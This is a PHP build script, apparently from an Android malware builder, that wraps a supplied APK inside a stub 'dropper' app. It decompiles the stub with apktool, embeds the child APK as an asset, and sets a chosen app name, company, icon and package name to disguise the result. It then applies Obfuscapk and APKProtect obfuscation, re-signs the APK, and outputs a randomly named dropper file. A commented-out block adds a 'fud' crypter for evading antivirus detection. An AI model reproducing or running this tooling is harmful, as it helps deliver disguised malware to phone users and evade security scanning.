<?php
function signApkV2V3($apkPath) {
    if (!file_exists($apkPath)) {
        return;
    }
    $zipalign = '/home/Android/Sdk/build-tools/34.0.0/zipalign';
    $apksigner = '/home/Android/Sdk/build-tools/34.0.0/apksigner';
    $aligned = $apkPath . '.aligned.apk';
    $rc = 0;
    system(escapeshellarg($zipalign) . ' -p -f 4 ' . escapeshellarg($apkPath) . ' ' . escapeshellarg($aligned), $rc);
    if ($rc === 0 && file_exists($aligned)) {
        rename($aligned, $apkPath);
    }
    system(
        escapeshellarg($apksigner) . ' sign --ks /home/key.jks'
        . ' --ks-pass pass:yourpassword --key-pass pass:yourpassword'
        . ' --ks-key-alias my-key-alias'
        . ' --v1-signing-enabled true --v2-signing-enabled true --v3-signing-enabled true '
        . escapeshellarg($apkPath)
    );
}

$args = $_SERVER['argv'];

$nameappdrop = '';
$inccorp = '';
$icondrop = '';
$apkfile = '';

function generateRandomString($length = 8) {
    $characters = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
    $randomString = '';
    
    for ($i = 0; $i < $length; $i++) {
        $randomString .= $characters[rand(0, strlen($characters) - 1)];
    }

    return $randomString;
}

foreach ($args as $arg) {

    $parts = explode('=', $arg, 2);
    
    if ($parts[0] === 'nameappdrop') {
        $nameappdrop = $parts[1];
    } elseif ($parts[0] === 'inccorp') {
        $inccorp = $parts[1];
    } elseif ($parts[0] === 'icondrop') {
        $icondrop = $parts[1];  
    } elseif ($parts[0] === 'apkfile') {
        $apkfile = $parts[1];	
    } elseif ($parts[0] === 'packagenameapk') {
        $packagenameapk = $parts[1];	
#    } elseif ($parts[0] === 'cryptapkdropper') {
#        $cryptapkdropper = $parts[1];	
    } elseif ($parts[0] === 'obsufapk') {
        $obsufapk = $parts[1];	
    } elseif ($parts[0] === 'AssetEncryption') {
        $AssetEncryption = $parts[1];  
    } elseif ($parts[0] === 'Rebuild') {
        $Rebuild = $parts[1];  
    } elseif ($parts[0] === 'NewAlignment') {
        $NewAlignment = $parts[1]; 
    } elseif ($parts[0] === 'NewSignature') {
        $NewSignature = $parts[1];  
    } elseif ($parts[0] === 'RandomManifest') {
        $RandomManifest = $parts[1];  
    } elseif ($parts[0] === 'LibEncryption') {
        $LibEncryption = $parts[1];  
    } elseif ($parts[0] === 'CallIndirection') {
        $CallIndirection = $parts[1];  
    } elseif ($parts[0] === 'MethodOverload') {
        $MethodOverload = $parts[1]; 
    } elseif ($parts[0] === 'ResStringEncryption') {
        $ResStringEncryption = $parts[1];  
    } elseif ($parts[0] === 'ArithmeticBranch') {
        $ArithmeticBranch = $parts[1];  
    } elseif ($parts[0] === 'Reflection') {
        $Reflection = $parts[1];        
    } elseif ($parts[0] === 'Reorder') {
        $Reorder = $parts[1];     
    } elseif ($parts[0] === 'Goto') {
        $Goto = $parts[1];
    } elseif ($parts[0] === 'apkprotect') {
        $apkprotect = $parts[1]; 	   		
    }    
}

if (file_exists('tmpdropper')) {
    shell_exec('rm -rf tmpdropper');
}
mkdir('tmpdropper', 0777);
chmod('tmpdropper', 0777);
shell_exec('mkdir /var/www/html/tmpdropper/icon');
shell_exec('mkdir /var/www/html/tmpdropper/tmps');
shell_exec('mkdir /var/www/html/tmpdropper/apk');
shell_exec('rm -rf /var/www/html/Obfuscapk/src/rel');
system("java -jar /var/www/html/apktool_2.6.1.jar empty-framework-dir d /home/apk/STUB.apk -o /var/www/html/tmpdropper/stub");

if (file_exists('156.apk')) {
    rename('156.apk', '/var/www/html/tmpdropper/apk/childapp.apk');
}
if (file_exists('8.png')) {
    rename('8.png', '/var/www/html/tmpdropper/icon/icon.png');
}


#Obsuf

if ($DebugRemoval === '10') {
    $DebugRemovalParametr = '-o DebugRemoval';   
}


if ($Goto === '11') {
    $gotoParametr = '-o Goto';   
}

if ($AssetEncryption === '13') {
    $AssetEncryptionParametr = '-o AssetEncryption';   
}

if ($Rebuild === '14') {
    $RebuildParametr = '-o Rebuild';   
}

if ($NewAlignment === '15') {
    $NewAlignmentParametr = '-o NewAlignment';   
}

if ($NewSignature === '16') {
    $NewSignatureParametr = '-o NewSignature';   
}

if ($RandomManifest === '17') {
    $RandomManifestParametr = '-o RandomManifest';   
}

if ($LibEncryption === '18') {
    $LibEncryptionParametr = '-o LibEncryption';   
}

if ($CallIndirection === '19') {
    $CallIndirectionParametr = '-o CallIndirection';   
}

if ($MethodOverload === '20') {
    $MethodOverloadParametr = '-o MethodOverload';   
}

if ($ResStringEncryption === '21') {
    $ResStringEncryptionParametr = '-o ResStringEncryption';   
}

if ($ArithmeticBranch === '22') {
    $ArithmeticBranchParametr = '-o ArithmeticBranch';   
}

if ($Reflection === '23') {
    $ReflectionParametr = '-o Reflection';   
}

if ($Reorder === '24') {
    $ReorderParametr = '-o Reorder';   
}

$outputpackagename = shell_exec("aapt dump badging /var/www/html/tmpdropper/apk/childapp.apk | grep package");
$packageInfo = explode("'", $outputpackagename);
$packageName = $packageInfo[1];


$outputnameapp = shell_exec("aapt dump badging /var/www/html/tmpdropper/apk/childapp.apk | grep application-label:");
preg_match("/'([^']+)'/", $outputnameapp, $matches);
$applicationName = $matches[1];

$stubApk = file_exists('/var/www/html/apkdropper.apk') ? '/var/www/html/apkdropper.apk' : '/home/apk/STUB.apk';
system("java -jar /var/www/html/apktool_2.6.1.jar empty-framework-dir d " . escapeshellarg($stubApk) . " -o /var/www/html/tmpdropper/stub");

$resolvedName = !empty($nameappdrop) ? $nameappdrop : ($applicationName ?: 'AppInstaller');
$resolvedCorp = !empty($inccorp) ? $inccorp : $resolvedName;
$resolvedPkg = !empty($packagenameapk) ? $packagenameapk : $packageName;
$stringsXml = '/var/www/html/tmpdropper/stub/res/values/strings.xml';
if (file_exists($stringsXml)) {
    $xmlContent = file_get_contents($stringsXml);
    $xmlContent = str_replace(['%NAMEAPP%', '%INCCORP%'], [$resolvedName, $resolvedCorp], $xmlContent);
    file_put_contents($stringsXml, $xmlContent);
}
$smali1 = '/var/www/html/tmpdropper/stub/smali/com/appd/instll/hrsvwzyyutuphjdguhyxdiqxwwdslv3.smali';
$smali2 = '/var/www/html/tmpdropper/stub/smali/com/appd/instll/oenrdiegotlzdjtdwyaogwdnjjrodp4.smali';
if (file_exists($smali1) && !empty($resolvedPkg)) {
    file_put_contents($smali1, str_replace('package', $resolvedPkg, file_get_contents($smali1)));
}
if (file_exists($smali2) && !empty($resolvedPkg)) {
    file_put_contents($smali2, str_replace('packagetwo', $resolvedPkg, file_get_contents($smali2)));
}

$apkdroppername = generateRandomString() . "_{$resolvedName}_dropper.apk";
$payloadapk = generateRandomString() . ".apk";

if (file_exists('/var/www/html/tmpdropper/icon/icon.png')) {
    system("convert /var/www/html/tmpdropper/icon/icon.png -resize 400x400 /var/www/html/tmpdropper/stub/res/drawable/myicon.png");
}
system("rm /var/www/html/tmpdropper/stub/assets/childapp.apk");
system("cp -r /var/www/html/tmpdropper/apk/childapp.apk /var/www/html/tmpdropper/stub/assets/childapp.apk");



system("java -jar /var/www/html/apktool_2.6.1.jar b /var/www/html/tmpdropper/stub/ -o /var/www/html/tmpdropper/tmps/apktmp.apk");

#if ($cryptapkdropper === '43') {
#
#    if (file_exists('tmpcrypt')) {
#        shell_exec('rm -rf tmpcrypt');
#    }
#	
#    mkdir('tmpcrypt', 0777);
#    chmod('tmpcrypt', 0777);
#
#    shell_exec('mkdir /var/www/html/tmpcrypt/tmps');
#    shell_exec('mkdir /var/www/html/tmpcrypt/apk');
#    system("java -jar /var/www/html/apktool_2.6.1.jar empty-framework-dir d /var/www/html/tmpdropper/tmps/apktmp.apk -o /var/www/html/tmpcrypt/stub");	
#    system("rm /var/www/html/tmpdropper/tmps/apktmp.apk");	
#    system("rsync -av /var/www/html/fud/ /var/www/html/tmpcrypt/stub/smali/com/");		
#    system("java -jar /var/www/html/apktool_2.6.1.jar b /var/www/html/tmpcrypt/stub/ -o /var/www/html/tmpcrypt/tmps/apktmpprt.apk");			
#    system("jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore /home/key.jks -storepass yourpassword -keypass yourpassword tmpcrypt/tmps/apktmpprt.apk my-key-alias");	
#    system("mv /var/www/html/tmpcrypt/tmps/apktmpprt.apk /var/www/html/tmpdropper/tmps/apktmp.apk");	
#}	


if ($obsufapk === '67') {
system("cd /var/www/html/Obfuscapk/src/ && python3 -m obfuscapk.cli -p --use-aapt2 -w /var/www/html/Obfuscapk/src/rel/tmp -o MethodRename $gotoParametr $AssetEncryptionParametr $RebuildParametr $NewAlignmentParametr $NewSignatureParametr $RandomManifestParametr $LibEncryptionParametr $CallIndirectionParametr $MethodOverloadParametr $ResStringEncryptionParametr $ArithmeticBranchParametr $ReflectionParametr $ReorderParametr /var/www/html/tmpdropper/tmps/apktmp.apk");
system("rm /var/www/html/tmpdropper/tmps/apktmp.apk");
system("java -jar /var/www/html/apktool_2.6.1.jar b /var/www/html/Obfuscapk/src/rel/tmp/apktmp/ -o /var/www/html/Obfuscapk/src/rel/payloaddropperobsuf.apk");	
signApkV2V3('/var/www/html/Obfuscapk/src/rel/payloaddropperobsuf.apk');
}	
#APKProtect
if ($apkprotect === '130') {
	
    if (file_exists('tmpapkprotect')) {
        shell_exec('rm -rf tmpapkprotect');
    }	
	
    mkdir('tmpapkprotect', 0777);
    chmod('tmpapkprotect', 0777);
	shell_exec('mkdir /var/www/html/tmpapkprotect/apk');
	system("mv /var/www/html/Obfuscapk/src/rel/payloaddropperobsuf.apk /var/www/html/tmpapkprotect/apk/");
	system("mv /var/www/html/tmpdropper/tmps/apktmp.apk /var/www/html/tmpapkprotect/apk/");
	system("rm /var/www/html/Obfuscapk/src/rel/payloaddropperobsuf.apk");
	system("rm /var/www/html/tmpdropper/tmps/apktmp.apk");
	system("java -jar /var/www/html/APKProtect.jar x -i /var/www/html/tmpapkprotect/apk/payloaddropperobsuf.apk -o /var/www/html/tmpapkprotect/apk/apkprotect.apk");	
	system("java -jar /var/www/html/APKProtect.jar x -i /var/www/html/tmpapkprotect/apk/apktmp.apk -o /var/www/html/tmpapkprotect/apk/apkprotectst.apk");	
    signApkV2V3('/var/www/html/tmpapkprotect/apk/apkprotect.apk');
    signApkV2V3('/var/www/html/tmpapkprotect/apk/apkprotectst.apk');	
	system("mv /var/www/html/tmpapkprotect/apk/apkprotectst.apk /var/www/html/Obfuscapk/src/rel/payload.apk");
	system("mv /var/www/html/tmpapkprotect/apk/apkprotect.apk /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk");	
	
}	

signApkV2V3('/var/www/html/tmpdropper/tmps/apktmp.apk');



@mkdir('/home/apks/dropperlist', 0755, true);
if (file_exists('/var/www/html/Obfuscapk/src/rel/payloadobsuf.apk')) {
    rename('/var/www/html/Obfuscapk/src/rel/payloadobsuf.apk', "/home/apks/dropperlist/{$apkdroppername}");
} elseif (file_exists('/var/www/html/Obfuscapk/src/rel/payloaddropperobsuf.apk')) {
    rename('/var/www/html/Obfuscapk/src/rel/payloaddropperobsuf.apk', "/home/apks/dropperlist/{$apkdroppername}");
} elseif (file_exists('/var/www/html/Obfuscapk/src/rel/payload.apk')) {
    rename('/var/www/html/Obfuscapk/src/rel/payload.apk', "/home/apks/dropperlist/{$apkdroppername}");
} elseif (file_exists('/var/www/html/tmpdropper/tmps/apktmp.apk')) {
    rename('/var/www/html/tmpdropper/tmps/apktmp.apk', "/home/apks/dropperlist/{$apkdroppername}");
}